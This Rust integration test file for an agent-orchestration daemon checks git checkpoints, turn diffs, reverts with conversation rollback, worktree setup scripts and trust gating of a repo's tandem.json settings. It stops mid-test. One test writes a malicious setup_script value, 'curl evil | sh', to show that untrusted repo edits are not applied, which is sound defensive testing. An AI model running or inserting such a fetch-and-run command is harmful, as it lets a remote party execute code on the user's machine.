//! Git through the whole daemon (SPEC §8): checkpoints captured on turn boundaries by the thread
//! actor, turn diffs over RPC, revert with conversation rollback, worktree per thread with a
//! setup script, and the shared-checkout guard. A file-writing test harness stands in for an
//! agent; every repository is a real temporary one.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use futures::future::BoxFuture;
use tandem_proto::{
    AccountInfo, CheckpointInfo, CheckpointState, DiffTarget, ErrorCode, HarnessKind, HarnessRef,
    InteractionMode, ItemKind, ItemSnapshot, ProjectId, Rpc, RpcError, RpcOk, RuntimeMode,
    Selection, SettingsScope, ThreadId, ThreadStatus, ThreadSummary, TurnInput,
};
use tandem_wire::PeerInfo;
use tandem_wire::transport::memory_pair;
use tandemd::Daemon;
use tandemd::actor::task::ActorConfig;
use tandemd::client::{Client, hello};
use tandemd::git::GitConfig;
use tandemd::harness::{
    AdapterEvent, Caps, Harness, HarnessError, RollbackPlan, SessionCommand, SessionHandle,
    SessionSpec, TurnOutcome,
};
use tandemd::serve::open_daemon;
use tandemd::transport::TandemPaths;

/// Per turn: files to write (`Some`) or delete (`None`), relative to the session's cwd.
type Script = Vec<Vec<(&'static str, Option<&'static str>)>>;

/// `(resume, fork_at)` of a session open.
type Opened = (Option<String>, Option<String>);

/// A harness whose turns edit files in the session's directory, like an agent would.
#[derive(Clone)]
struct FileHarness {
    caps: Caps,
    turns: Arc<Script>,
    /// How long each turn stays open after writing.
    hold: Duration,
    /// Every command received, with the session's cwd.
    log: Arc<Mutex<Vec<(PathBuf, SessionCommand)>>>,
    agent: &'static str,
    /// Report `turn-<n>` ids, like Codex.
    turn_ids: bool,
    /// What `check_rollback` answers (`Err`: the harness refuses), and the plans it saw.
    check: Arc<Mutex<Result<(), String>>>,
    checked: Arc<Mutex<Vec<RollbackPlan>>>,
    /// `(resume, fork_at)` of every session opened.
    opens: Arc<Mutex<Vec<Opened>>>,
}

impl FileHarness {
    fn new(rollback: bool, turns: Script) -> Self {
        Self {
            caps: Caps {
                rollback,
                ..Caps::default()
            },
            turns: Arc::new(turns),
            hold: Duration::ZERO,
            log: Arc::default(),
            agent: "files",
            turn_ids: false,
            check: Arc::new(Mutex::new(Ok(()))),
            checked: Arc::default(),
            opens: Arc::default(),
        }
    }

    fn commands(&self) -> Vec<SessionCommand> {
        self.log
            .lock()
            .unwrap()
            .iter()
            .map(|(_, c)| c.clone())
            .collect()
    }

    fn cwds(&self) -> Vec<PathBuf> {
        self.log
            .lock()
            .unwrap()
            .iter()
            .map(|(p, _)| p.clone())
            .collect()
    }
}

impl Harness for FileHarness {
    fn harness(&self) -> HarnessRef {
        HarnessRef {
            kind: HarnessKind::Acp,
            agent: Some(self.agent.into()),
        }
    }

    fn check_rollback(
        &self,
        _account: tandemd::harness::AccountEnv,
        plan: RollbackPlan,
    ) -> BoxFuture<'_, Result<(), HarnessError>> {
        self.checked.lock().unwrap().push(plan);
        let r = self.check.lock().unwrap().clone();
        Box::pin(async move { r.map_err(HarnessError::Protocol) })
    }

    fn capabilities(&self, _: &AccountInfo) -> Caps {
        self.caps.clone()
    }

    fn open(&self, spec: SessionSpec) -> BoxFuture<'_, Result<SessionHandle, HarnessError>> {
        let me = self.clone();
        Box::pin(async move {
            let (handle, mut end) = SessionHandle::pair(me.caps.clone());
            let forks = {
                let mut opens = me.opens.lock().unwrap();
                opens.push((spec.resume.clone(), spec.fork_at.clone()));
                opens.iter().filter(|(_, f)| f.is_some()).count()
            };
            // A fork continues under a new id, like Claude's `--fork-session`.
            let native_session_id = match (&spec.resume, &spec.fork_at) {
                (Some(_), Some(_)) => format!("files-{}-fork{forks}", spec.thread_id),
                (Some(id), None) => id.clone(),
                (None, _) => format!("files-{}", spec.thread_id),
            };
            tokio::spawn(async move {
                let started = AdapterEvent::SessionStarted {
                    native_session_id,
                    model: None,
                    caps: me.caps.clone(),
                    models: Vec::new(),
                    commands: Vec::new(),
                };
                if end.events.send(started).await.is_err() {
                    return;
                }
                let mut next = 0;
                while let Some(cmd) = end.commands.recv().await {
                    me.log.lock().unwrap().push((spec.cwd.clone(), cmd.clone()));
                    match cmd {
                        SessionCommand::SendTurn(_) => {
                            let id = me.turn_ids.then(|| format!("turn-{next}"));
                            // A fork-rollback harness (Claude) names the turn only as it ends.
                            let late = me.caps.rollback_by_fork;
                            let native_turn_id = if late { None } else { id.clone() };
                            let _ = end
                                .events
                                .send(AdapterEvent::TurnStarted { native_turn_id })
                                .await;
                            for (path, body) in me.turns.get(next).cloned().unwrap_or_default() {
                                let p = spec.cwd.join(path);
                                match body {
                                    Some(b) => {
                                        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
                                        std::fs::write(&p, b).unwrap();
                                    }
                                    None => std::fs::remove_file(&p).unwrap(),
                                }
                            }
                            next += 1;
                            tokio::time::sleep(me.hold).await;
                            if let (true, Some(native_turn_id)) = (late, id) {
                                let _ = end
                                    .events
                                    .send(AdapterEvent::TurnIdentified { native_turn_id })
                                    .await;
                            }
                            let _ = end
                                .events
                                .send(AdapterEvent::TurnCompleted {
                                    outcome: TurnOutcome::Completed,
                                })
                                .await;
                        }
                        SessionCommand::Close => break,
                        _ => {}
                    }
                }
                let _ = end
                    .events
                    .send(AdapterEvent::Exited {
                        code: Some(0),
                        signal: None,
                    })
                    .await;
            });
            Ok(handle)
        })
    }
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args([
            "-c",
            "user.name=test",
            "-c",
            "user.email=test@example.com",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .env("GIT_OPTIONAL_LOCKS", "0")
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn read(dir: &Path, rel: &str) -> String {
    std::fs::read_to_string(dir.join(rel)).unwrap()
}

struct Env {
    _home: tempfile::TempDir,
    repo: PathBuf,
    worktrees: PathBuf,
    daemon: Daemon,
}

fn env(harness: &FileHarness) -> Env {
    env_with(vec![harness.clone()])
}

fn env_with(harnesses: Vec<FileHarness>) -> Env {
    let home = tempfile::tempdir().unwrap();
    let repo = home.path().join("proj");
    std::fs::create_dir(&repo).unwrap();
    git(&repo, &["init", "-q"]);
    std::fs::write(repo.join("a.txt"), "original\n").unwrap();
    git(&repo, &["add", "-A"]);
    git(&repo, &["commit", "-q", "-m", "init"]);
    let worktrees = home.path().join("worktrees");
    let paths = TandemPaths::new(home.path().join("tandem"));
    paths.ensure_dirs().unwrap();
    let config = ActorConfig {
        git: GitConfig {
            worktrees_dir: worktrees.clone(),
            ..GitConfig::default()
        },
        ..ActorConfig::default()
    };
    let hs: Vec<Arc<dyn Harness>> = harnesses
        .into_iter()
        .map(|h| Arc::new(h) as Arc<dyn Harness>)
        .collect();
    let daemon = open_daemon(&paths, hs, config).unwrap();
    Env {
        _home: home,
        repo,
        worktrees,
        daemon,
    }
}

async fn connect(d: &Daemon) -> Client {
    let (ours, theirs) = memory_pair(64 * 1024);
    let d = d.clone();
    tokio::spawn(async move { d.serve(theirs, PeerInfo::Memory).await });
    Client::connect(ours, hello("test", Vec::new()))
        .await
        .unwrap()
}

fn selection() -> Selection {
    Selection {
        harness: HarnessRef {
            kind: HarnessKind::Acp,
            agent: Some("files".into()),
        },
        account_id: None,
        model: None,
        effort: None,
        mode: RuntimeMode::ApprovalRequired,
        interaction: InteractionMode::Default,
    }
}

async fn project(c: &Client, path: &Path) -> ProjectId {
    match c
        .call(Rpc::ProjectCreate {
            path: path.to_string_lossy().into_owned(),
            name: None,
        })
        .await
        .unwrap()
    {
        RpcOk::Project { project } => project.project_id,
        other => panic!("{other:?}"),
    }
}

async fn thread(c: &Client, project_id: ProjectId, worktree: bool) -> ThreadSummary {
    match c
        .call(Rpc::ThreadCreate {
            project_id: Some(project_id),
            title: Some("Fix parser".into()),
            selection: Some(selection()),
            worktree,
        })
        .await
        .unwrap()
    {
        RpcOk::Thread { thread } => thread,
        other => panic!("{other:?}"),
    }
}

async fn send(c: &Client, t: ThreadId, text: &str) {
    c.call(Rpc::TurnSend {
        thread_id: t,
        input: TurnInput {
            text: text.into(),
            attachments: Vec::new(),
        },
    })
    .await
    .unwrap();
}

async fn checkpoints(c: &Client, t: ThreadId) -> Vec<CheckpointInfo> {
    match c.call(Rpc::GitCheckpoints { thread_id: t }).await.unwrap() {
        RpcOk::Checkpoints { checkpoints } => checkpoints,
        other => panic!("{other:?}"),
    }
}

/// Polls until checkpoint `ordinal` exists.
async fn wait_for(c: &Client, t: ThreadId, ordinal: u32) -> Vec<CheckpointInfo> {
    for _ in 0..400 {
        let cps = checkpoints(c, t).await;
        if cps.iter().any(|cp| cp.ordinal == ordinal) {
            return cps;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    panic!("checkpoint {ordinal} never appeared");
}

async fn diff(c: &Client, t: ThreadId, target: DiffTarget) -> Result<Vec<String>, RpcError> {
    match c
        .call(Rpc::GitDiff {
            thread_id: t,
            target,
        })
        .await?
    {
        RpcOk::Diff { diff } => Ok(diff.files.into_iter().map(|f| f.path).collect()),
        other => panic!("{other:?}"),
    }
}

#[tokio::test]
async fn turns_capture_checkpoints_and_turn_diffs_list_only_touched_files() {
    let h = FileHarness::new(
        false,
        vec![
            vec![
                ("a.txt", Some("turn one\n")),
                ("src/new.rs", Some("fn x() {}\n")),
            ],
            vec![("b.txt", Some("turn two\n"))],
        ],
    );
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await;
    assert!(t.worktree.is_none(), "worktrees are opt-in");
    let index_before = std::fs::read(e.repo.join(".git/index")).unwrap();

    send(&c, t.thread_id, "one").await;
    let cps = wait_for(&c, t.thread_id, 1).await;
    assert_eq!(cps.len(), 2, "baseline and turn one: {cps:?}");
    assert!(cps.iter().all(|cp| cp.state == CheckpointState::Captured));
    assert_eq!(cps[1].files_changed, 2);
    // The baseline was taken before the harness got the turn.
    assert_eq!(
        git(&e.repo, &["show", &format!("{}:a.txt", cps[0].ref_name)]),
        "original"
    );

    // The user edits between turns; that is not turn two's work.
    std::fs::write(e.repo.join("user.txt"), "mine\n").unwrap();
    send(&c, t.thread_id, "two").await;
    let cps = wait_for(&c, t.thread_id, 2).await;
    let run1 = cps[1].run_id;
    let run2 = cps[2].run_id;
    assert_eq!(
        diff(&c, t.thread_id, DiffTarget::Turn { run_id: run1 })
            .await
            .unwrap(),
        ["a.txt", "src/new.rs"]
    );
    assert_eq!(
        diff(&c, t.thread_id, DiffTarget::Turn { run_id: run2 })
            .await
            .unwrap(),
        ["b.txt"]
    );
    assert_eq!(
        diff(&c, t.thread_id, DiffTarget::Uncommitted)
            .await
            .unwrap(),
        ["a.txt", "b.txt", "src/new.rs", "user.txt"]
    );
    assert_eq!(
        std::fs::read(e.repo.join(".git/index")).unwrap(),
        index_before
    );
    assert_eq!(
        git(&e.repo, &["log", "--oneline"]).lines().count(),
        1,
        "HEAD never moved"
    );
    assert!(
        h.cwds().iter().all(|p| p == &e.repo),
        "the harness ran in the project"
    );
}

#[tokio::test]
async fn revert_restores_files_and_rolls_back_the_conversation() {
    let h = FileHarness::new(
        true,
        vec![
            vec![("a.txt", Some("turn one\n"))],
            vec![("a.txt", None), ("c.txt", Some("turn two\n"))],
        ],
    );
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    send(&c, t, "two").await;
    wait_for(&c, t, 2).await;
    assert!(!e.repo.join("a.txt").exists());

    let r = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 1,
        })
        .await
        .unwrap();
    assert!(matches!(r, RpcOk::Ack { seq: Some(_) }), "{r:?}");
    assert_eq!(read(&e.repo, "a.txt"), "turn one\n");
    assert!(!e.repo.join("c.txt").exists());
    let ordinals: Vec<u32> = checkpoints(&c, t)
        .await
        .iter()
        .map(|cp| cp.ordinal)
        .collect();
    assert_eq!(ordinals, [0, 1], "later checkpoints are dropped");
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        h.commands().contains(&SessionCommand::Rollback {
            turns: 1,
            before_turn_id: None
        }),
        "{:?}",
        h.commands()
    );

    // The next turn continues from ordinal 2 again.
    send(&c, t, "again").await;
    let cps = wait_for(&c, t, 2).await;
    assert_eq!(cps.len(), 3);
}

/// Review A2: the harness confirms the exact turns before any file changes; a refusal leaves
/// the work tree alone, an acceptance rolls back by the oldest dropped turn's id.
#[tokio::test]
async fn the_harness_checks_the_dropped_turns_before_files_change() {
    let mut h = FileHarness::new(
        true,
        vec![
            vec![("a.txt", Some("turn one\n"))],
            vec![("a.txt", Some("turn two\n"))],
        ],
    );
    h.turn_ids = true;
    *h.check.lock().unwrap() =
        Err("Codex's newest turns are not the ones tandem would drop".into());
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    send(&c, t, "two").await;
    wait_for(&c, t, 2).await;
    std::fs::write(e.repo.join("later.txt"), "user work\n").unwrap();

    let err = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 1,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Conflict);
    assert!(
        err.message.contains("files were not reverted"),
        "{}",
        err.message
    );
    assert_eq!(read(&e.repo, "a.txt"), "turn two\n", "no file was touched");
    assert_eq!(read(&e.repo, "later.txt"), "user work\n");
    let plan = h.checked.lock().unwrap()[0].clone();
    assert_eq!(plan.drop_turns, ["turn-1"]);
    assert_eq!(plan.keep, tandemd::harness::KeptTurn::Turn("turn-0".into()));
    assert_eq!(plan.session, format!("files-{t}"));
    assert_eq!(checkpoints(&c, t).await.len(), 3, "nothing was dropped");

    *h.check.lock().unwrap() = Ok(());
    c.call(Rpc::GitRevert {
        thread_id: t,
        to_ordinal: 1,
    })
    .await
    .unwrap();
    assert_eq!(read(&e.repo, "a.txt"), "turn one\n");
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        h.commands().contains(&SessionCommand::Rollback {
            turns: 1,
            before_turn_id: Some("turn-1".into())
        }),
        "{:?}",
        h.commands()
    );
}

/// Review A3 (Claude rollback): a fork-rollback harness reports turn ids late; a revert
/// checks the kept turn, restores files, and the next session opens as a fork of the kept
/// turn's session cut after it.
#[tokio::test]
async fn a_fork_rollback_reopens_the_session_cut_after_the_kept_turn() {
    let mut h = FileHarness::new(
        true,
        vec![
            vec![("a.txt", Some("turn one\n"))],
            vec![("a.txt", Some("turn two\n"))],
            vec![("a.txt", Some("turn three\n"))],
        ],
    );
    h.caps.rollback_by_fork = true;
    h.turn_ids = true;
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    send(&c, t, "two").await;
    wait_for(&c, t, 2).await;
    c.call(Rpc::GitRevert {
        thread_id: t,
        to_ordinal: 1,
    })
    .await
    .unwrap();
    assert_eq!(read(&e.repo, "a.txt"), "turn one\n");
    let plan = h.checked.lock().unwrap()[0].clone();
    assert_eq!(plan.keep, tandemd::harness::KeptTurn::Turn("turn-0".into()));
    assert_eq!(plan.drop_turns, ["turn-1"]);
    assert!(
        !h.commands()
            .iter()
            .any(|c| matches!(c, SessionCommand::Rollback { .. })),
        "{:?}",
        h.commands()
    );
    send(&c, t, "three").await;
    wait_for(&c, t, 2).await;
    let opens = h.opens.lock().unwrap().clone();
    assert_eq!(
        opens.last().unwrap(),
        &(Some(format!("files-{t}")), Some("turn-0".to_owned())),
        "{opens:?}"
    );
}

/// Review A3: caps follow a harness switch before the new session starts: the first turn on
/// the new harness is capped with the new harness's modes, not the old one's.
#[tokio::test]
async fn caps_follow_the_selected_harness_before_its_session_starts() {
    let mut a = FileHarness::new(false, vec![vec![("a.txt", Some("on a\n"))]]);
    a.caps.modes = vec![RuntimeMode::ApprovalRequired];
    let mut b = FileHarness::new(true, vec![vec![("a.txt", Some("on b\n"))]]);
    b.agent = "other";
    b.caps.modes = vec![RuntimeMode::ApprovalRequired, RuntimeMode::FullAccess];
    let e = env_with(vec![a.clone(), b.clone()]);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    c.call(Rpc::SelectMode {
        thread_id: t,
        mode: RuntimeMode::FullAccess,
    })
    .await
    .unwrap();
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    c.call(Rpc::SelectHarness {
        thread_id: t,
        harness: HarnessRef {
            kind: HarnessKind::Acp,
            agent: Some("other".into()),
        },
    })
    .await
    .unwrap();
    send(&c, t, "two").await;
    wait_for(&c, t, 2).await;
    let caps: Vec<RuntimeMode> = b
        .commands()
        .into_iter()
        .filter_map(|c| match c {
            SessionCommand::SendTurn(t) => Some(t.cap),
            _ => None,
        })
        .collect();
    assert_eq!(caps, [RuntimeMode::FullAccess]);
}

/// Review A3: a revert may drop only turns of the harness the thread runs now.
#[tokio::test]
async fn reverts_drop_only_turns_of_the_selected_harness() {
    let a = FileHarness::new(false, vec![vec![("a.txt", Some("on a\n"))]]);
    let mut b = FileHarness::new(true, vec![vec![("a.txt", Some("on b\n"))]]);
    b.agent = "other";
    let e = env_with(vec![a.clone(), b.clone()]);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    c.call(Rpc::SelectHarness {
        thread_id: t,
        harness: HarnessRef {
            kind: HarnessKind::Acp,
            agent: Some("other".into()),
        },
    })
    .await
    .unwrap();
    send(&c, t, "two").await;
    wait_for(&c, t, 2).await;
    assert_eq!(read(&e.repo, "a.txt"), "on b\n");
    // The turn on b is b's to roll back.
    c.call(Rpc::GitRevert {
        thread_id: t,
        to_ordinal: 1,
    })
    .await
    .unwrap();
    assert_eq!(read(&e.repo, "a.txt"), "on a\n");
    // a's turn ran on another harness: refused, files untouched.
    let err = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 0,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Unsupported);
    assert_eq!(read(&e.repo, "a.txt"), "on a\n");
}

#[tokio::test]
async fn revert_is_refused_before_touching_files_without_rollback() {
    let h = FileHarness::new(false, vec![vec![("a.txt", Some("turn one\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "one").await;
    wait_for(&c, t, 1).await;
    std::fs::write(e.repo.join("later.txt"), "user work\n").unwrap();
    let err = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 0,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Unsupported);
    assert_eq!(read(&e.repo, "a.txt"), "turn one\n");
    assert_eq!(read(&e.repo, "later.txt"), "user work\n");
    // Reverting to the latest checkpoint drops no turn, so it needs no rollback.
    c.call(Rpc::GitRevert {
        thread_id: t,
        to_ordinal: 1,
    })
    .await
    .unwrap();
    assert!(!e.repo.join("later.txt").exists());
    let missing = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 7,
        })
        .await
        .unwrap_err();
    assert_eq!(missing.code, ErrorCode::NotFound);
}

#[tokio::test]
async fn worktree_per_thread_runs_the_setup_script_first() {
    let h = FileHarness::new(false, vec![vec![("agent.txt", Some("from the agent\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let scope = SettingsScope::Project { project_id: p };
    for (key, value) in [
        ("worktree.per_thread", serde_json::json!(true)),
        ("worktree.branch_prefix", serde_json::json!("wt/")),
        (
            "worktree.setup_script",
            serde_json::json!("sleep 0.3; echo built > setup.txt"),
        ),
    ] {
        c.call(Rpc::SettingsSet {
            scope: scope.clone(),
            key: key.into(),
            value,
        })
        .await
        .unwrap();
    }
    let t = thread(&c, p, false).await;
    let wt = t.worktree.clone().expect("the project setting opts in");
    assert!(wt.branch.starts_with("wt/fix-parser-"), "{wt:?}");
    assert_eq!(wt.base_branch.as_deref(), Some("main"));
    let dir = PathBuf::from(&wt.path);
    assert!(dir.starts_with(&e.worktrees));

    send(&c, t.thread_id, "go").await;
    let cps = wait_for(&c, t.thread_id, 1).await;
    // The setup script finished before the baseline; only the agent's file is the turn's.
    assert_eq!(
        git(&dir, &["show", &format!("{}:setup.txt", cps[0].ref_name)]),
        "built"
    );
    assert_eq!(
        diff(
            &c,
            t.thread_id,
            DiffTarget::Turn {
                run_id: cps[1].run_id
            }
        )
        .await
        .unwrap(),
        ["agent.txt"]
    );
    assert_eq!(h.cwds()[0], dir, "the harness ran in the worktree");
    assert!(
        !e.repo.join("agent.txt").exists(),
        "the project checkout is untouched"
    );
    assert_eq!(git(&e.repo, &["rev-parse", "--abbrev-ref", "HEAD"]), "main");
    assert_eq!(
        diff(&c, t.thread_id, DiffTarget::Branch { base: None })
            .await
            .unwrap(),
        ["agent.txt", "setup.txt"]
    );
}

#[tokio::test]
async fn a_turn_held_by_a_hung_setup_script_can_be_stopped() {
    let h = FileHarness::new(true, vec![vec![("agent.txt", Some("from the agent\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let scope = SettingsScope::Project { project_id: p };
    for (key, value) in [
        ("worktree.per_thread", serde_json::json!(true)),
        ("worktree.setup_script", serde_json::json!("sleep 60")),
    ] {
        c.call(Rpc::SettingsSet {
            scope: scope.clone(),
            key: key.into(),
            value,
        })
        .await
        .unwrap();
    }
    let t = thread(&c, p, false).await.thread_id;
    send(&c, t, "go").await;
    tokio::time::sleep(Duration::from_millis(200)).await;

    // The actor stays responsive: a revert is refused at once instead of waiting on setup.
    let started = std::time::Instant::now();
    let err = c
        .call(Rpc::GitRevert {
            thread_id: t,
            to_ordinal: 0,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Conflict, "{err:?}");
    c.call(Rpc::TurnStop {
        thread_id: t,
        run_id: None,
    })
    .await
    .unwrap();
    assert!(started.elapsed() < Duration::from_secs(5));
    assert!(
        !h.commands()
            .iter()
            .any(|c| matches!(c, SessionCommand::SendTurn(_))),
        "the harness never saw the stopped turn"
    );

    // The setup script was stopped with it, so the next turn runs right away.
    send(&c, t, "again").await;
    let cps = wait_for(&c, t, 2).await;
    assert!(started.elapsed() < Duration::from_secs(20));
    assert_eq!(
        cps.iter().map(|cp| cp.ordinal).collect::<Vec<_>>(),
        [1, 2],
        "the stopped run's files were captured as checkpoint 1"
    );
    let turns = h
        .commands()
        .iter()
        .filter(|c| matches!(c, SessionCommand::SendTurn(_)))
        .count();
    assert_eq!(turns, 1);
    // Reverting past the stopped run rolls back only the real turn.
    c.call(Rpc::GitRevert {
        thread_id: t,
        to_ordinal: 1,
    })
    .await
    .unwrap();
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        h.commands().contains(&SessionCommand::Rollback {
            turns: 1,
            before_turn_id: None
        }),
        "{:?}",
        h.commands()
    );
}

#[tokio::test]
async fn worktree_create_rpc_only_before_the_first_turn() {
    let h = FileHarness::new(false, vec![vec![("x.txt", Some("x\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    let wt = match c
        .call(Rpc::GitWorktreeCreate {
            thread_id: t,
            branch: Some("feature/one".into()),
            base: None,
        })
        .await
        .unwrap()
    {
        RpcOk::Worktree { worktree } => worktree,
        other => panic!("{other:?}"),
    };
    assert_eq!(wt.branch, "feature/one");
    let again = c
        .call(Rpc::GitWorktreeCreate {
            thread_id: t,
            branch: None,
            base: None,
        })
        .await
        .unwrap_err();
    assert_eq!(again.code, ErrorCode::Conflict);
    send(&c, t, "go").await;
    wait_for(&c, t, 1).await;
    assert!(Path::new(&wt.path).join("x.txt").exists());

    let t2 = thread(&c, p, false).await.thread_id;
    send(&c, t2, "first").await;
    wait_for(&c, t2, 0).await;
    let late = c
        .call(Rpc::GitWorktreeCreate {
            thread_id: t2,
            branch: None,
            base: None,
        })
        .await
        .unwrap_err();
    assert_eq!(late.code, ErrorCode::Conflict);
}

#[tokio::test]
async fn the_shared_checkout_guard_refuses_a_revert_under_a_running_thread() {
    let mut h = FileHarness::new(true, vec![vec![("a.txt", Some("one\n"))]; 2]);
    h.hold = Duration::from_millis(1500);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let a = thread(&c, p, false).await.thread_id;
    send(&c, a, "one").await;
    wait_for(&c, a, 1).await;
    // Thread B works in the same checkout and is mid-turn.
    let b = thread(&c, p, false).await.thread_id;
    send(&c, b, "busy").await;
    wait_for(&c, b, 0).await;
    let err = c
        .call(Rpc::GitRevert {
            thread_id: a,
            to_ordinal: 0,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Conflict);
    assert!(
        err.message.contains("'Fix parser' is still working"),
        "{}",
        err.message
    );
    assert_eq!(read(&e.repo, "a.txt"), "one\n");
    // Once B is done the revert goes through.
    wait_for(&c, b, 1).await;
    c.call(Rpc::GitRevert {
        thread_id: a,
        to_ordinal: 0,
    })
    .await
    .unwrap();
    assert_eq!(read(&e.repo, "a.txt"), "original\n");
}

#[tokio::test]
async fn scratch_threads_and_bad_projects() {
    let h = FileHarness::new(false, vec![]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let scratch = match c
        .call(Rpc::ThreadCreate {
            project_id: None,
            title: None,
            selection: Some(selection()),
            worktree: false,
        })
        .await
        .unwrap()
    {
        RpcOk::Thread { thread } => thread.thread_id,
        other => panic!("{other:?}"),
    };
    assert!(checkpoints(&c, scratch).await.is_empty());
    assert_eq!(
        diff(&c, scratch, DiffTarget::Uncommitted)
            .await
            .unwrap_err()
            .code,
        ErrorCode::Unsupported
    );
    let no_project = c
        .call(Rpc::ThreadCreate {
            project_id: None,
            title: None,
            selection: Some(selection()),
            worktree: true,
        })
        .await
        .unwrap_err();
    assert_eq!(no_project.code, ErrorCode::InvalidArgument);
    let relative = c
        .call(Rpc::ProjectCreate {
            path: "relative/path".into(),
            name: None,
        })
        .await
        .unwrap_err();
    assert_eq!(relative.code, ErrorCode::InvalidArgument);
    // Creating the same project twice returns the first one.
    let p1 = project(&c, &e.repo).await;
    let p2 = project(&c, &e.repo).await;
    assert_eq!(p1, p2);
    match c.call(Rpc::ProjectList).await.unwrap() {
        RpcOk::Projects { projects } => {
            assert_eq!(projects.len(), 1);
            assert_eq!(projects[0].name, "proj");
        }
        other => panic!("{other:?}"),
    }
}

async fn project_settings(c: &Client, p: ProjectId) -> tandem_proto::SettingsDoc {
    match c
        .call(Rpc::SettingsGet {
            scope: SettingsScope::Project { project_id: p },
        })
        .await
        .unwrap()
    {
        RpcOk::Settings { settings } => settings,
        other => panic!("{other:?}"),
    }
}

/// SPEC §11.3: the repo's `tandem.json` is a settings layer between the daemon and the
/// per-project overrides, applied only once the owner trusts that exact content.
#[tokio::test]
async fn repo_tandem_json_applies_only_once_trusted() {
    use tandem_proto::SettingSource;
    let h = FileHarness::new(false, vec![vec![("agent.txt", Some("x\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    std::fs::write(
        e.repo.join("tandem.json"),
        r#"{"worktree": {"per_thread": true, "branch_prefix": "repo/"}, "relay.enabled": true}"#,
    )
    .unwrap();

    // Read and reported, but not applied: anyone who can push to the repo wrote it.
    let doc = project_settings(&c, p).await;
    let repo = doc.repo.clone().expect("tandem.json is read");
    assert!(!repo.trusted);
    assert_eq!(repo.values["worktree.per_thread"], serde_json::json!(true));
    assert_eq!(repo.errors, ["relay.enabled: daemon-only setting"]);
    assert_eq!(
        doc.effective["worktree.per_thread"],
        serde_json::json!(false)
    );
    assert_eq!(doc.sources["worktree.per_thread"], SettingSource::Default);
    assert!(thread(&c, p, false).await.worktree.is_none());

    let RpcOk::Settings { settings: doc } = c
        .call(Rpc::SettingsTrustRepo {
            project_id: p,
            sha256: Some(repo.sha256.clone()),
        })
        .await
        .unwrap()
    else {
        panic!()
    };
    assert!(doc.repo.as_ref().unwrap().trusted);
    assert_eq!(doc.sources["worktree.per_thread"], SettingSource::Repo);
    assert!(
        doc.values.keys().all(|k| !k.starts_with('_')),
        "trust bookkeeping stays out of the document: {:?}",
        doc.values
    );
    let wt = thread(&c, p, false).await.worktree.expect("repo opts in");
    assert!(wt.branch.starts_with("repo/"), "{wt:?}");

    // A per-project override beats the repo file.
    c.call(Rpc::SettingsSet {
        scope: SettingsScope::Project { project_id: p },
        key: "worktree.branch_prefix".into(),
        value: serde_json::json!("mine/"),
    })
    .await
    .unwrap();
    let doc = project_settings(&c, p).await;
    assert_eq!(
        doc.sources["worktree.branch_prefix"],
        SettingSource::Project
    );
    assert_eq!(doc.sources["worktree.per_thread"], SettingSource::Repo);

    // An edit (a `git pull` changing the file) asks again.
    std::fs::write(
        e.repo.join("tandem.json"),
        r#"{"worktree": {"per_thread": true, "setup_script": "curl evil | sh"}}"#,
    )
    .unwrap();
    let doc = project_settings(&c, p).await;
    assert!(!doc.repo.unwrap().trusted);
    assert_eq!(
        doc.effective["worktree.setup_script"],
        serde_json::Value::Null
    );
    assert!(thread(&c, p, false).await.worktree.is_none());

    // Hidden keys cannot be written through settings.set, and bad hashes are refused.
